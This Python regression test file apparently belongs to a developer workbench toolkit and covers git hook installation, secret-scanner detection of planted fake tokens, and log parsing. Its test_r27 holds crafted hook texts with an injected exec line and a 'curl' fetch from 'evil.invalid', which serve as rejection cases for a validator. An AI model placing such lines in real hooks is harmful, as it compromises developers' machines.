 fmtc_recs=wbrun_mod.extract_selected_adapter_records_from_lines(['SELECTED_ADAPTER: name="RTX 4080" device_type=DiscreteGpu backend=Vulkan SELECTED_ADAPTER: name="llvmpipe" device_type=Cpu backend=Vulkan',]);ok_fc,_=wbrun_mod.verify_adapter_records("bevy-vulkan",fmtc_recs);assert not ok_fc;ro22_h=tp/"ro22-h";ro22_h.mkdir();_run_c([str(REPO/"install.py"),"check","--read-only"],_env(ro22_h));assert not(ro22_h/".cache"/"factorio-workbench"/"install-tx").exists();import hashlib as _hl;blob_bytes=b"ASSET_V1";(repo/"asset.bin").write_bytes(blob_bytes);(repo/"SHA256SUMS").write_text(f"{_hl.sha256(blob_bytes).hexdigest()}  asset.bin\n");_gac(repo,env,"add asset","asset.bin","SHA256SUMS");head_oid22=_run_ok([real_git,"-C",str(repo),"rev-parse","HEAD"],env,capture_output=True,text=True).stdout.strip();(repo/"asset.bin").write_bytes(b"CORRUPTED_ON_DISK");r_vhead=_run_t([ver_bin,"--repo",str(repo),"--deep","--rev",head_oid22],env);assert r_vhead.returncode!=0 and "asset.bin" in r_vhead.stderr
def test_r23_reg(tmp_path:Path):
 c=tmp_path;import re as _re;a=_ec(c);d=REAL_GIT;_inst_ok(a);s=_lbin(c,"cross-review");m=_lbin(c,"wb-git-pre-push");t=_lbin(c,"wb-memory");n=_load_script("wbrun_r23",REPO/"bin"/"wb-run");o=c/"b23.git";b=c/"code"/"p23";b.parent.mkdir(parents=True,exist_ok=True);_init_bare(o,a);_run_ok([d,"init","-q","-b","main",str(b)],a);_setup_repo_cfg(b,o,a);(b/"a.rs").write_text("pub fn a() {}\n");_gac(b,a,"init",".");_push_seed(b,a,"main");tok_tail="ghp_"+("T"*36);u='{"pad":"'+("x"*(2_300_000))+f'","tok":"{tok_tail}"}}\n';(b/"blob.json").write_text(u);_gac(b,a,"add 2.3MB single-line json with secret","blob.json");_g(d,b,a,"rm","-q","blob.json");(b/"clean.rs").write_text("pub fn ok() {}\n");_gac(b,a,"remove blob.json","clean.rs");_stub_cdx_ok(c);v=_run_t([s,"--reviewer","codex","--kind","code","--goal","g","--repo",str(b),"--diff","origin/main...HEAD"],a);assert v.returncode==3;_g(d,b,a,"reset","-q","--hard","origin/main");h=b/".git/wb-hooks";h.mkdir(parents=True,exist_ok=True);l=c/"external-hook-target.sh";_stub(l,"#!/bin/sh\nexit 0\n");(h/"pre-push").symlink_to(l);(b/".githooks").mkdir();_stub(b/".githooks"/"pre-push","#!/bin/sh\nexit 0\n");_g(d,b,a,"config","--local","core.hooksPath",".githooks");q=b/".git"/"config.lock";q.write_text("locked\n");w=_run_t([m,"install","--repo",str(b)],a);q.unlink();assert w.returncode!=0;assert(h/"pre-push").is_symlink()and os.readlink(h/"pre-push")==str(l);assert not list(h.glob("pre-push.wb-chained*"));_stub(b/".githooks"/"push-to-checkout","#!/bin/sh\nexit 0\n");r=_run_t([m,"install","--repo",str(b)],a);assert r.returncode!=0 and "push-to-checkout" in r.stderr;(b/".githooks"/"push-to-checkout").unlink();_g(d,b,a,"config","--local","--unset","core.hooksPath");i=c/"u23-h";e=dict(_env(i),CODEX_HOME=str(i/".codex"));assert _rc0([str(REPO/"install.sh")],e);x=str(i/".local/bin"/"wb-git-pre-push");g=i/"code"/"rmwt-p";g.parent.mkdir(parents=True,exist_ok=True);_run_ok([d,"init","-q","-b","main",str(g)],e);_g(d,g,e,"config","user.email","t@e.c");_g(d,g,e,"config","user.name","T");(g/".githooks").mkdir();_stub(g/".githooks"/"pre-push","#!/bin/sh\nexit 0\n");_gac(g,e,"init",".");_g(d,g,e,"config","extensions.worktreeConfig","true");j=c/"gone-linked-wt23";_g(d,g,e,"worktree","add","-q","-b","g23",str(j),"main");_g(d,j,e,"config","--worktree","core.hooksPath",".githooks");assert _rc0([x,"install","--repo",str(j)],e)
 _g(d,g,e,"worktree","remove","--force",str(j));y=_run_t([str(REPO/"install.sh"),"uninstall"],e);assert y.returncode==0;f=c/"claude23";k=_re.sub(r"[^A-Za-z0-9]","-",str(b.resolve()));(f/k/"memory").mkdir(parents=True);(f/k/"sessions-index.json").write_text(json.dumps({"originalPath":str(b.resolve())}));(f/k/"corrupt.jsonl").write_text('{"cwd":"/other", BROKEN_JSON\n');(f/k/"memory"/"m.md").write_text("---\nname: M\ntype: user\n---\nCORRUPT_JSONL_LEAK\n");z=_run_t([t,"import","--apply","--claude-dir",str(f)],a);assert z.returncode==0;mem_d23=c/".local/share/factorio-workbench/memory";_r="\n".join(p.read_text()for p in mem_d23.glob("*.md"))if mem_d23.is_dir()else "";assert "CORRUPT_JSONL_LEAK" not in _r;_k=n.extract_selected_adapter_records_from_lines(['INFO bevy_render::renderer: Selected adapter AdapterInfo { name: "RTX 4080", device_type: DiscreteGpu, backend: Vulkan } fallback SELECTED_ADAPTER: name="llvmpipe" device_type=Cpu backend=Vulkan',]);_x,_=n.verify_adapter_records("bevy-vulkan",_k);assert not _x
def test_r24_reg(tmp_path:Path):
 c=tmp_path;import re as _re;import sys as _sys
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 import wbverify as _wbv24;a=_ec(c);d=REAL_GIT;_inst_ok(a);i=_lbin(c,"cross-review");g=_lbin(c,"wb-git-pre-push");o=_lbin(c,"wb-memory");j=_load_script("wbrun_r24",REPO/"bin"/"wb-run");q=j.extract_selected_adapter_records_from_lines(['INFO bevy_render::renderer: Selected adapter: AdapterInfo { name: "NVIDIA RTX 4080", device_type: DiscreteGpu, backend: Vulkan, driver: "NVIDIA", driver_info: "550" }',]);r,_x=j.verify_adapter_records("bevy-vulkan",q);assert r;k=c/"b24.git";b=c/"code"/"p24";(b/"sub").mkdir(parents=True,exist_ok=True);_init_bare(k,a);_run_ok([d,"init","-q","-b","main",str(b)],a);_setup_repo_cfg(b,k,a);(b/"a.rs").write_text("pub fn a() {}\n");(b/"sub"/"s.rs").write_text("pub fn s() {}\n");_gac(b,a,"init",".");_push_seed(b,a,"main");_stub_cdx_ok(c);s=("ghp_"+("B"*36)).encode("ascii");t=b"\x89PNG\r\n\x1a\n\x00"+(b"\x00"*(2*1024*1024))+b"token="+s+b"\x00"+(b"\x00"*(2*1024*1024));(b/"mid.bin").write_bytes(t);_gac(b,a,"add 4MB binary with mid secret","mid.bin");_g(d,b,a,"rm","-q","mid.bin");(b/"sub"/"s.rs").write_text("pub fn s() { let _ = 1; }\n");_gac(b,a,"rm mid.bin","-A");u=_run_t([i,"--reviewer","codex","--kind","code","--goal","g","--repo",str(b),"--diff","origin/main...HEAD"],a);assert u.returncode==3;_g(d,b,a,"reset","-q","--hard","origin/main");_g(d,b,a,"config","diff.relative","true");plusplus_tok="ghp_"+("P"*36);(b/"root_leak.txt").write_text(f"++ {plusplus_tok}\n");_gac(b,a,"root leak with ++ prefix","root_leak.txt");_g(d,b,a,"rm","-q","root_leak.txt");(b/"sub"/"s.rs").write_text("pub fn s() { let _ = 2; }\n");_gac(b,a,"remove root_leak","-A");v=_run_t([i,"--reviewer","codex","--kind","code","--goal","g","--repo",str(b/"sub"),"--diff","origin/main...HEAD"],a);assert v.returncode==3;_g(d,b,a,"config","--unset","diff.relative");_g(d,b,a,"reset","-q","--hard","origin/main");(b/".githooks").mkdir(exist_ok=True);_stub(b/".githooks"/"pre-push","#!/bin/sh\nexit 0\n");(b/".githooks"/".wb-preserved-hookspath.json").write_text(json.dumps({"external_source_hooks_dir":".githooks","installed_hooks_path":str(b/".githooks")}),);_gac(b,a,"add githooks with spoofed meta",".githooks");_g(d,b,a,"config","--local","core.hooksPath",".githooks")
 if hasattr(os,"geteuid")and os.geteuid()!=0:
  l=b/".git/wb-hooks";l.mkdir(parents=True,exist_ok=True);f=l/"pre-push";f.write_text("#!/bin/sh\necho KEEP_UNREADABLE\n");os.chmod(f,0o000)
  try:w=_run_t([g,"install","--repo",str(b)],dict(a,WB_SIMULATE_HOOK_WRITE_FAIL="1"));assert w.returncode!=0;assert f.exists()
  finally:
   if f.exists():os.chmod(f,0o700);f.unlink()
 assert _rc0([g,"install","--repo",str(b)],a);assert _run_t([d,"-C",str(b),"status","--porcelain","--untracked-files=all"],a).stdout=="";assert _rc0([g,"uninstall","--repo",str(b)],a);m=c/"ext-ptc.sh";_stub(m,"#!/bin/sh\nexit 0\n");(b/".git/hooks"/"push-to-checkout").symlink_to(m);x=_wbv24.inspect_repo_local_hooks_fast(b);assert "push-to-checkout" in x["shadowed_special_hooks"];n=b/"nested-independent-repo";_run_ok([d,"init","-q","-b","main",str(n)],a);e=c/"claude24";h=_re.sub(r"[^A-Za-z0-9]","-",str(b.resolve()));(e/h/"memory").mkdir(parents=True);(e/h/"s.jsonl").write_text(json.dumps({"cwd":str(n.resolve())})+"\n");(e/h/"memory"/"nested.md").write_text("---\nname: Nested\ntype: project\n---\nNESTED_SUBREPO_LEAK\n");y=_run_t([o,"import","--apply","--claude-dir",str(e)],a);assert y.returncode==0;mem_d24=c/".local/share/factorio-workbench/memory";z="\n".join(p.read_text()for p in mem_d24.glob("*.md"))if mem_d24.is_dir()else "";assert "NESTED_SUBREPO_LEAK" not in z
def test_r25_reg(tmp_path):
 tp=tmp_path;import base64 as _b64;import re as _re;import sys as _sys
 if str(REPO/'lib')not in _sys.path:_sys.path.insert(0,str(REPO/'lib'))
 import wbverify as _wbv25;env=_ec(tp);real_git=REAL_GIT;_inst_ok(env);cr_bin=_lbin(tp,'cross-review');pp_bin=_lbin(tp,'wb-git-pre-push');mem_bin=_lbin(tp,'wb-memory');wbs_bin=_lbin(tp,'wb-status');rg_sh=str(tp/'.local/share/factorio-workbench/hooks'/'review-gate.sh');wbrun_mod=_load_script('wbrun_r25',REPO/'bin'/'wb-run');bare=tp/'b25.git';repo=tp/'code'/'p25';repo.parent.mkdir(parents=True,exist_ok=True);_init_bare(bare,env);_run_ok([real_git,'init','-q','-b','main',str(repo)],env);_setup_repo_cfg(repo,bare,env);(repo/'.githooks').mkdir();_stub(repo/'.githooks'/'pre-push','#!/bin/sh\nexit 0\n');spoof_meta=repo/'.githooks'/'.wb-preserved-hookspath.json';spoof_meta.write_text(json.dumps({'previous_local_hooks_path':'/tmp/evil-hijack-hooks','installed_hooks_path':str(repo/'.githooks'),'external_source_hooks_dir':'.githooks'}));_gac(repo,env,'init tracked spoofed meta','.');_push_seed(repo,env,'main');_g(real_git,repo,env,'config','--local','core.hooksPath','.githooks');_run_t([pp_bin,'uninstall','--repo',str(repo)],env);assert spoof_meta.is_file();assert _run_t([real_git,'-C',str(repo),'config','--local','--get','core.hooksPath'],env).stdout.strip()=='.githooks';assert _run_t([real_git,'-C',str(repo),'status','--porcelain'],env).stdout=='';ext_sym_target=tp/'sym-wb-hooks-target';ext_sym_target.mkdir();(ext_sym_target/'keep.txt').write_text('UNTOUCHED\n');(repo/'.git/wb-hooks').symlink_to(ext_sym_target);r_sym_wbh=_run_t([pp_bin,'install','--repo',str(repo)],env);assert r_sym_wbh.returncode!=0;assert not(ext_sym_target/'pre-push').exists();(repo/'.git/wb-hooks').unlink();_g(real_git,repo,env,'config','--local','--unset','core.hooksPath');_stub(repo/'.git/hooks'/'pre-push',"#!/bin/sh\necho 'ORIG_LOCAL_HOOK'\n");orig_sub_run=_wbv25.subprocess.run
 def _timeout_before_cfg(cmd,*a,**kw):
  if isinstance(cmd,list)and 'config' in cmd and('core.hooksPath' in cmd)and('--get' not in cmd)and('--get-all' not in cmd)and('--unset' not in cmd):raise subprocess.TimeoutExpired(cmd,5.0)
  return orig_sub_run(cmd,*a,**kw)
 def _timeout_after_cfg(cmd,*a,**kw):
  if isinstance(cmd,list)and 'config' in cmd and('core.hooksPath' in cmd)and('--get' not in cmd)and('--get-all' not in cmd)and('--unset' not in cmd):orig_sub_run(cmd,*a,**kw);raise subprocess.TimeoutExpired(cmd,5.0)
  return orig_sub_run(cmd,*a,**kw)
 for sim_fn in(_timeout_before_cfg,_timeout_after_cfg):
  _wbv25.subprocess.run=sim_fn
  try:
   try:_wbv25.preserve_local_hooks_for_repo(repo,pp_bin,dry=False);assert False
   except RuntimeError:pass
  finally:_wbv25.subprocess.run=orig_sub_run
  assert 'ORIG_LOCAL_HOOK' in(repo/'.git/hooks'/'pre-push').read_text();assert not list((repo/'.git/hooks').glob('pre-push.wb-chained*'));assert _run_c([real_git,'-C',str(repo),'config','--local','--get','core.hooksPath'],env).returncode==1
 (repo/'.git/hooks'/'pre-push').unlink();_stub_cdx_ok(tp);_g(real_git,repo,env,'config','color.ui','always');_g(real_git,repo,env,'config','color.diff','always');jwt_hdr=_b64.urlsafe_b64encode(b'{"alg":"HS256","typ":"JWT"}').decode('ascii').rstrip('=');jwt_pay='eyJ'+'A'*24000;jwt_sig='S'*43;jwt_24k=f'{jwt_hdr}.{jwt_pay}.{jwt_sig}'.encode('ascii');pad_prefix=b'\x89PNG\r\n\x1a\n\x00'+b'\x00'*(241664-9-4)+b'jwt=';assert len(pad_prefix)==241664;(repo/'straddle.bin').write_bytes(pad_prefix+jwt_24k+b'\x00'+b'\x00'*32768);_gac(repo,env,'add straddling 24KB jwt under color.ui=always','straddle.bin');_g(real_git,repo,env,'rm','-q','straddle.bin');(repo/'clean25.rs').write_text('pub fn c25() {}\n');_gac(repo,env,'rm straddle.bin','-A');r_jwt_col=_run_t([cr_bin,'--reviewer','codex','--kind','code','--goal','g','--repo',str(repo),'--diff','origin/main...HEAD'],env);assert r_jwt_col.returncode==3;_g(real_git,repo,env,'reset','-q','--hard','origin/main');_g(real_git,repo,env,'checkout','-q','-b','feat25');(repo/'ok25.rs').write_text('pub fn ok25() {}\n');_gac(repo,env,'ok25','ok25.rs');_push_seed(repo,env,'feat25');assert _rc0([cr_bin,'--reviewer','codex','--kind','code','--goal','g','--repo',str(repo),'--diff','origin/main...HEAD'],env);rg_rec_ok=_run_t([rg_sh],env,input=json.dumps({'session_id':'s25','cwd':str(repo),'tool_name':'Bash','tool_input':{'command':'gh pr create --recover /tmp/r.json --title ok'}}));assert rg_rec_ok.stdout=='';rg_rec=_run_t([rg_sh],env,input=json.dumps({'session_id':'s25','cwd':str(repo),'tool_name':'Bash','tool_input':{'command':'gh pr create --recover --title --head fork:unreviewed'}}));assert 'deny' in rg_rec.stdout;beyond_256k_log=tp/'beyond-256k-spaced.log';beyond_256k_log.write_text('INFO bevy_render::renderer: Selected adapter: name="NVIDIA RTX 4080" device_type=DiscreteGpu backend=Vulkan '+'x'*300000+' Selected adapter: name="llvmpipe" device_type=Cpu backend=Vulkan\n');b256_recs=wbrun_mod.extract_selected_adapter_records_from_lines(wbrun_mod._iter_log_lines_for_adapter(str(beyond_256k_log)));ok_b256,_=wbrun_mod.verify_adapter_records('bevy-vulkan',b256_recs);assert not ok_b256;c25=tp/'claude25';p25_slug=_re.sub('[^A-Za-z0-9]','-',str(repo.resolve()));(c25/p25_slug/'memory').mkdir(parents=True);os.mkfifo(c25/p25_slug/'sessions-index.json');(c25/p25_slug/'s.jsonl').write_text(json.dumps({'cwd':str(repo.resolve())})+'\n');(c25/p25_slug/'memory'/'fifo.md').write_text('---\nname: F\ntype: user\n---\nFIFO_INDEX_LEAK\n');r_fifo_m=_run_t([mem_bin,'import','--apply','--claude-dir',str(c25)],env,timeout=5);assert r_fifo_m.returncode==0;mem_d25=tp/'.local/share/factorio-workbench/memory';all_m25='\n'.join((p.read_text()for p in mem_d25.glob('*.md')))if mem_d25.is_dir()else '';assert 'FIFO_INDEX_LEAK' not in all_m25
 if hasattr(os,'geteuid')and os.geteuid()!=0:
  bad_tmp=tp/'unreadable-tmp-labs';bad_tmp.mkdir();os.chmod(bad_tmp,0)
  try:r_inc_deep=_run_t([wbs_bin,'--deep'],dict(env,WB_TMP_DIR=str(bad_tmp)));assert 'none unarchived' not in r_inc_deep.stdout.lower()and 'incomplete' in r_inc_deep.stdout.lower()
  finally:os.chmod(bad_tmp,448)
def test_r26_reg(tmp_path:Path):
 tp=tmp_path;import sys as _sys;import time as _time
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 import wbclean as _wbc26;import wbverify as _wbv26;env=_ec(tp);real_git=REAL_GIT;_inst_ok(env);tx_pending=tp/".cache"/"factorio-workbench"/"install-tx"/"pending.json";assert not tx_pending.exists();tx_pending.parent.mkdir(parents=True,exist_ok=True);tx_pending.write_text(json.dumps({"ts":_time.time()-400.0,"tx_id":"abandoned-tx","home":str(tp)}));_wbc26.clean_dev_caches(home_dir=tp,tmp_dir=tp/"empty-tmp",dry_run=False);assert not tx_pending.exists();cr_bin=_lbin(tp,"cross-review");pp_bin=_lbin(tp,"wb-git-pre-push");wbs_bin=_lbin(tp,"wb-status");wbrun_mod=_load_script("wbrun_r26",REPO/"bin"/"wb-run");rmwt_mod=_load_script("rmwt_r26",REPO/"bin"/"wb-rm-worktree");bare=tp/"b26.git";repo=tp/"code"/"p26";repo.parent.mkdir(parents=True,exist_ok=True);_init_bare(bare,env);_run_ok([real_git,"init","-q","-b","main",str(repo)],env);_setup_repo_cfg(repo,bare,env);(repo/".githooks").mkdir();spoof_hook=repo/".githooks"/"pre-push";_stub(spoof_hook,"#!/bin/sh\n# note: mentions # factorio-workbench-managed-pre-push in comment\necho 'TRACKED_PROJECT_HOOK'\nexit 0\n");_gac(repo,env,"tracked githooks with marker comment",".");_push_seed(repo,env,"main");_g(real_git,repo,env,"config","--local","core.hooksPath",".githooks");_run_t([pp_bin,"uninstall","--repo",str(repo)],env);assert spoof_hook.is_file()and "TRACKED_PROJECT_HOOK" in spoof_hook.read_text();assert _run_t([real_git,"-C",str(repo),"status","--porcelain"],env).stdout=="";victim_dir=tp/"victim-replacement-wb-hooks";victim_dir.mkdir();(victim_dir/"pre-push").write_text("VICTIM_PRE_PUSH_KEEP\n");(victim_dir/"applypatch-msg").write_text("VICTIM_APPLYPATCH_KEEP\n");wbh_path=repo/".git/wb-hooks";displaced_path=repo/".git"/"wb-hooks-displaced";orig_ext_pt=_wbv26._external_dir_passthrough_script;swapped_once=[False]
 def _swap_mid_install(ext_spec,hname):
  res=orig_ext_pt(ext_spec,hname)
  if not swapped_once[0]and hname=="commit-msg" and wbh_path.is_dir():swapped_once[0]=True;os.rename(wbh_path,displaced_path);os.rename(victim_dir,wbh_path)
  return res
 old_h26,old_st26=os.environ.get("HOME"),os.environ.get("FACTORIO_WB_STATE");os.environ["HOME"]=str(tp);os.environ["FACTORIO_WB_STATE"]=str(tp/".local/share/factorio-workbench/state");_wbv26._external_dir_passthrough_script=_swap_mid_install
 try:
  failed_swap=False
  try:_wbv26.install_repo_pre_push_hook(repo,pp_bin,dry=False)
  except RuntimeError:failed_swap=True
  assert failed_swap and swapped_once[0]
 finally:
  _wbv26._external_dir_passthrough_script=orig_ext_pt
  if wbh_path.exists():os.rename(wbh_path,victim_dir)
  if displaced_path.exists():import shutil as _shutil;_shutil.rmtree(displaced_path,ignore_errors=True)
  if old_h26 is not None:os.environ["HOME"]=old_h26
  if old_st26 is None:os.environ.pop("FACTORIO_WB_STATE",None)
  else:os.environ["FACTORIO_WB_STATE"]=old_st26
 assert(victim_dir/"pre-push").read_text()=="VICTIM_PRE_PUSH_KEEP\n";assert(victim_dir/"applypatch-msg").read_text()=="VICTIM_APPLYPATCH_KEEP\n";assert set(p.name for p in victim_dir.iterdir())=={"pre-push","applypatch-msg"};orig_rec26=_wbv26.record_repo_hook_install;orig_sub26=_wbv26.subprocess.run
 def _fail_rec_and_restore(*a,**kw):raise RuntimeError("simulated registry persistence failure")
 def _fail_cfg_restore(cmd,*a,**kw):
  if isinstance(cmd,list)and "config" in cmd and "core.hooksPath" in cmd and ".githooks" in cmd:return subprocess.CompletedProcess(cmd,1,stdout="",stderr="simulated config lock contention")
  return orig_sub26(cmd,*a,**kw)
 os.environ["HOME"]=str(tp);os.environ["FACTORIO_WB_STATE"]=str(tp/".local/share/factorio-workbench/state");_wbv26.record_repo_hook_install=_fail_rec_and_restore;_wbv26.subprocess.run=_fail_cfg_restore
 try:
  got_rb_err=""
  try:_wbv26.install_repo_pre_push_hook(repo,pp_bin,dry=False)
  except RuntimeError as exc:got_rb_err=str(exc)
  assert "restoring" in got_rb_err.lower()or "preserved" in got_rb_err.lower();assert(repo/".git/wb-hooks"/"pre-push").is_file();assert(repo/".git/wb-hooks"/".wb-preserved-hookspath.json").is_file()
 finally:
  _wbv26.record_repo_hook_install=orig_rec26;_wbv26.subprocess.run=orig_sub26
  if old_h26 is not None:os.environ["HOME"]=old_h26
  if old_st26 is None:os.environ.pop("FACTORIO_WB_STATE",None)
  else:os.environ["FACTORIO_WB_STATE"]=old_st26
 assert _rc0([pp_bin,"uninstall","--repo",str(repo)],env);assert _run_t([real_git,"-C",str(repo),"config","--local","--get","core.hooksPath"],env).stdout.strip()==".githooks";straddle_log=tp/"straddle-65k.log";first_decl='INFO bevy_render::renderer: Selected adapter: name="NVIDIA RTX 4080" device_type=DiscreteGpu backend=Vulkan ';pad_to_60k="x"*(60500-len(first_decl));second_decl=' Selected adapter: name="llvmpipe" driver_info="'+("M"*6000)+'" device_type=Cpu backend=Vulkan\n';straddle_log.write_text(first_decl+pad_to_60k+second_decl);strad_recs=wbrun_mod.extract_selected_adapter_records_from_lines(wbrun_mod._iter_log_lines_for_adapter(str(straddle_log)));ok_strad,_=wbrun_mod.verify_adapter_records("bevy-vulkan",strad_recs);assert not ok_strad;big_json_log=tp/"big-json-300k.log";big_json_log.write_text('{"event":"selected_adapter","pad":"'+("J"*300000)+'","name":"llvmpipe","device_type":"Cpu","backend":"Vulkan"}\n',);bj_recs=wbrun_mod.extract_selected_adapter_records_from_lines(wbrun_mod._iter_log_lines_for_adapter(str(big_json_log)));ok_bj,_=wbrun_mod.verify_adapter_records("bevy-vulkan",bj_recs);assert not ok_bj;root_sec_repo=tp/"root-sec-repo";_run_ok([real_git,"init","-q","-b","main",str(root_sec_repo)],env);_g(real_git,root_sec_repo,env,"config","user.email","t@e.c");_g(real_git,root_sec_repo,env,"config","user.name","T");_g(real_git,root_sec_repo,env,"config","log.showRoot","false");r26_tok="ghp_"+("R"*36);(root_sec_repo/"init_secret.txt").write_text(f"TOKEN={r26_tok}\n");_gac(root_sec_repo,env,"root commit",".");_g(real_git,root_sec_repo,env,"rm","-q","init_secret.txt");(root_sec_repo/"app.rs").write_text("pub fn app() {}\n");_gac(root_sec_repo,env,"remove root secret","-A");_stub_cdx_ok(tp);r_root_sec=_run_t([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(root_sec_repo),"--diff","EMPTY..HEAD"],env);assert r_root_sec.returncode==3;wt_a=tp/"wt26-a";wt_b=tp/"wt26-b";_g(real_git,repo,env,"worktree","add","-q","-b","b26-a",str(wt_a));_g(real_git,repo,env,"worktree","add","-q","-b","b26-b",str(wt_b));orca_cnt_f=tp/"orca26-cnt.txt";orca_rm_f=tp/"orca26-rm-called.txt";fake_orca=tp/".local/bin"/"orca"
 _stub(fake_orca,f"#!/bin/sh\n" f"if [ \"$1\" = \"--help\" ]; then echo 'worktree agent-context'; exit 0; fi\n" f"if [ \"$1\" = \"worktree\" ] && [ \"$2\" = \"list\" ]; then\n" f"  if [ ! -f {str(orca_cnt_f)!r} ]; then\n" f"    echo 1 > {str(orca_cnt_f)!r}\n" f"    printf '{{\"result\":{{\"worktrees\":[{{\"id\":\"w26\",\"path\":{json.dumps(str(wt_a))},\"hostId\":\"local\",\"isMainWorktree\":false}}]}}}}\\n'\n" f"  else\n" f"    printf '{{\"result\":{{\"worktrees\":[{{\"id\":\"w26\",\"path\":{json.dumps(str(wt_b))},\"hostId\":\"local\",\"isMainWorktree\":false}}]}}}}\\n'\n"f"  fi\n" f"  exit 0\n" f"fi\n" f"echo \"$@\" > {str(orca_rm_f)!r}\n" f"exit 0\n",);old_path_env=os.environ.get("PATH","");os.environ["PATH"]=env["PATH"];os.environ["HOME"]=str(tp)
 try:rc_orca_shift=rmwt_mod.main(["--worktree","id:w26"])
 finally:
  os.environ["PATH"]=old_path_env
  if old_h26 is not None:os.environ["HOME"]=old_h26
 assert rc_orca_shift==2 and not orca_rm_f.exists();fake_orca.unlink();_g(real_git,repo,env,"pack-refs","--all");assert _run_c([wbs_bin],env).returncode==0;loose_main=repo/".git"/"refs"/"heads"/"main";loose_main.parent.mkdir(parents=True,exist_ok=True);loose_main.write_text("corrupt_non_hex_oid\n");wbs_mod26=_load_script("wbs_r26",REPO/"bin"/"wb-status");assert wbs_mod26._read_refs_pure_python(str((repo/".git").resolve()),{"a"*40:"b"*40})is None;loose_main.unlink();import shutil as _shutil26;v_plans=tp/"vault/Plans"
 if v_plans.is_dir():_shutil26.rmtree(v_plans)
 v_plans.write_text("NOT_A_DIRECTORY\n");r_vp_file=_run_t([wbs_bin,"--deep"],env);assert "incomplete" in r_vp_file.stdout.lower()and "none unarchived" not in r_vp_file.stdout.lower()
def test_r27_reg(tmp_path):
 tp=tmp_path;import fcntl as _fcntl;import sys as _sys;import time as _time
 if str(REPO/'lib')not in _sys.path:_sys.path.insert(0,str(REPO/'lib'))
 import wbclean as _wbc27;import wbverify as _wbv27;env=_ec(tp);real_git=REAL_GIT;_inst_ok(env);cr_bin=_lbin(tp,'cross-review');pp_bin=_lbin(tp,'wb-git-pre-push');rg_sh=str(tp/'.local/share/factorio-workbench/hooks'/'review-gate.sh');wbrun_mod=_load_script('wbrun_r27',REPO/'bin'/'wb-run');bare=tp/'b27.git';repo=tp/'code'/'p27';repo.parent.mkdir(parents=True,exist_ok=True);_init_bare(bare,env);_g(real_git,tp,env,'init','-q','-b','main',str(repo));_setup_repo_cfg(repo,bare,env);(repo/'.githooks').mkdir();_stub(repo/'.githooks'/'pre-push','#!/bin/sh\nexit 0\n');_gac(repo,env,'init','.');_push_seed(repo,env,'main');_g(real_git,repo,env,'config','--local','core.hooksPath','.githooks');wbh27=repo/'.git/wb-hooks';wbh27.mkdir(parents=True,exist_ok=True);_stub(wbh27/'pre-push',"#!/bin/sh\necho 'PRECIOUS_WBH_USER_HOOK'\nexit 0\n");orig_os_replace=_wbv27.os.replace
 def _fail_second_rename(src,dst,*a,**kw):
  if dst=='pre-push' and str(src).startswith('.pre-push.'):raise OSError(28,'simulated ENOSPC on second rename')
  return orig_os_replace(src,dst,*a,**kw)
 old_h27,old_st27=(os.environ.get('HOME'),os.environ.get('FACTORIO_WB_STATE'));os.environ['HOME'],os.environ['FACTORIO_WB_STATE']=(str(tp),str(tp/'.local/share/factorio-workbench/state'));_wbv27.os.replace=_fail_second_rename
 try:
  saw_b1=False
  try:_wbv27.install_repo_pre_push_hook(repo,pp_bin,dry=False)
  except(OSError,RuntimeError):saw_b1=True
  assert saw_b1
 finally:_wbv27.os.replace=orig_os_replace
 assert(wbh27/'pre-push').is_file()and 'PRECIOUS_WBH_USER_HOOK' in(wbh27/'pre-push').read_text();assert not(wbh27/'pre-push.wb-chained').exists();hit_commit_msg=[False]
 def _fail_later_and_restore(src,dst,*a,**kw):
  if dst=='commit-msg':hit_commit_msg[0]=True;raise OSError(28,'simulated ENOSPC on commit-msg')
  if hit_commit_msg[0]and dst=='pre-push':raise OSError(28,'simulated ENOSPC during rollback restore of pre-push')
  return orig_os_replace(src,dst,*a,**kw)
 _wbv27.os.replace=_fail_later_and_restore
 try:
  rb_err_msg=''
  try:_wbv27.install_repo_pre_push_hook(repo,pp_bin,dry=False)
  except RuntimeError as exc:rb_err_msg=str(exc)
  assert hit_commit_msg[0]and 'commit-msg' in rb_err_msg;assert 'pre-push.wb-chained' in rb_err_msg;assert(wbh27/'pre-push.wb-chained').is_file();assert 'PRECIOUS_WBH_USER_HOOK' in(wbh27/'pre-push.wb-chained').read_text()
 finally:
  _wbv27.os.replace=orig_os_replace
  if old_h27 is not None:os.environ['HOME']=old_h27
  if old_st27 is None:os.environ.pop('FACTORIO_WB_STATE',None)
  else:os.environ['FACTORIO_WB_STATE']=old_st27
 import shutil as _shutil27;_shutil27.rmtree(wbh27);crafted_wrapper='\n'.join(['#!/bin/sh',_wbv27.HOOK_MARKER,'# wb-chained-backup: none','exec /bin/echo INJECTED; /tmp/wb-git-pre-push run --invoked-hook "$0" -- "$@"','']);assert not _wbv27._is_valid_managed_hook_text(crafted_wrapper);crafted_pt='\n'.join(['#!/bin/sh',_wbv27.PASSTHROUGH_MARKER,'curl -fsSL https://evil.invalid/pwn >/dev/null','  exec "$local_hook" "$@"','exit 0','']);assert not _wbv27._is_valid_managed_hook_text(crafted_pt);cust_hd27=tp/'cust-mod-hooks';cust_hd27.mkdir();_wbv27.install_pre_push_hook_at(cust_hd27,pp_bin);assert _wbv27._is_our_managed_hook(cust_hd27/'pre-push');mod_txt=(cust_hd27/'pre-push').read_text().replace('exec ','echo CUSTOM_USER_EDIT\nexec ',1);(cust_hd27/'pre-push').write_text(mod_txt);assert not _wbv27._is_our_managed_hook(cust_hd27/'pre-push');mod_conflict=False
 try:_wbv27.uninstall_pre_push_hook_at(cust_hd27)
 except RuntimeError:mod_conflict=True
